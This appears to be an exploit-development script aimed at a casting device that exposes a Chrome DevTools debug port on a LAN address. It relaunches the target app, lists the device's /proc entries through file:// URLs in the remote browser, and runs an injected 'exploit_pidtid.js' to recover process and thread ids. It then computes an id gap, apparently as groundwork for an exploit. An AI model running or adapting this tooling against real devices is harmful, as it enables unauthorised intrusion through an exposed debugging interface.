import subprocess, re, time, json, sys
def run(cmd, timeout=20):
    try: return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout).stdout
    except subprocess.TimeoutExpired: return ''
def cdp_alive(): return 'webSocketDebuggerUrl' in run("curl -s -m 2 http://192.168.9.96:9222/json", 3)
def relaunch():
    run('timeout 20 python3 /tmp/cast_relaunch.py >/dev/null 2>&1', 21)
    for _ in range(20):
        time.sleep(1)
        if cdp_alive(): return True
    return False
def list_dir(url, wait=1500):
    out=run(f"timeout 14 node /tmp/list_dir2.mjs '{url}' {wait}", 15)
    try: return json.loads(out.strip().splitlines()[-1]).get('names',[])
    except Exception: return []
def evalpid():
    for _ in range(60):
        if not cdp_alive(): return None
        out=run('timeout 8 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"', 9)
        m=re.search(r'ret=(\d+)', out)
        if m: return int(m.group(1))>>16
        time.sleep(1)
    return None
def tasklist(pid):
    for _ in range(3):
        th=[int(n) for n in list_dir(f'file:///proc/{pid}/task/', 900) if n.isdigit()]
        if th: return th
    return []
if __name__=='__main__':
    if not cdp_alive(): relaunch()
    before=set(int(n) for n in list_dir('file:///proc/') if n.isdigit())
    ok=relaunch()
    time.sleep(2)
    after=set(int(n) for n in list_dir('file:///proc/', 2000) if n.isdigit())
    new=sorted(after-before)
    P=evalpid()
    if P is None:
        # CDP died; relaunch and try once more
        relaunch(); time.sleep(2)
        after=set(int(n) for n in list_dir('file:///proc/', 2000) if n.isdigit())
        new=sorted(after-before)
        P=evalpid()
    G=None; tasks=[]
    for _ in range(3):
        for pid in new:
            th=tasklist(pid)
            if len(th)>2:
                tasks=th; G=min(th); break
        if G is not None: break
    print(json.dumps({'ok':ok,'P':P,'G':G,'gap':((P-G)%4096) if (P is not None and G is not None) else None,'new':new,'tasks':tasks}))
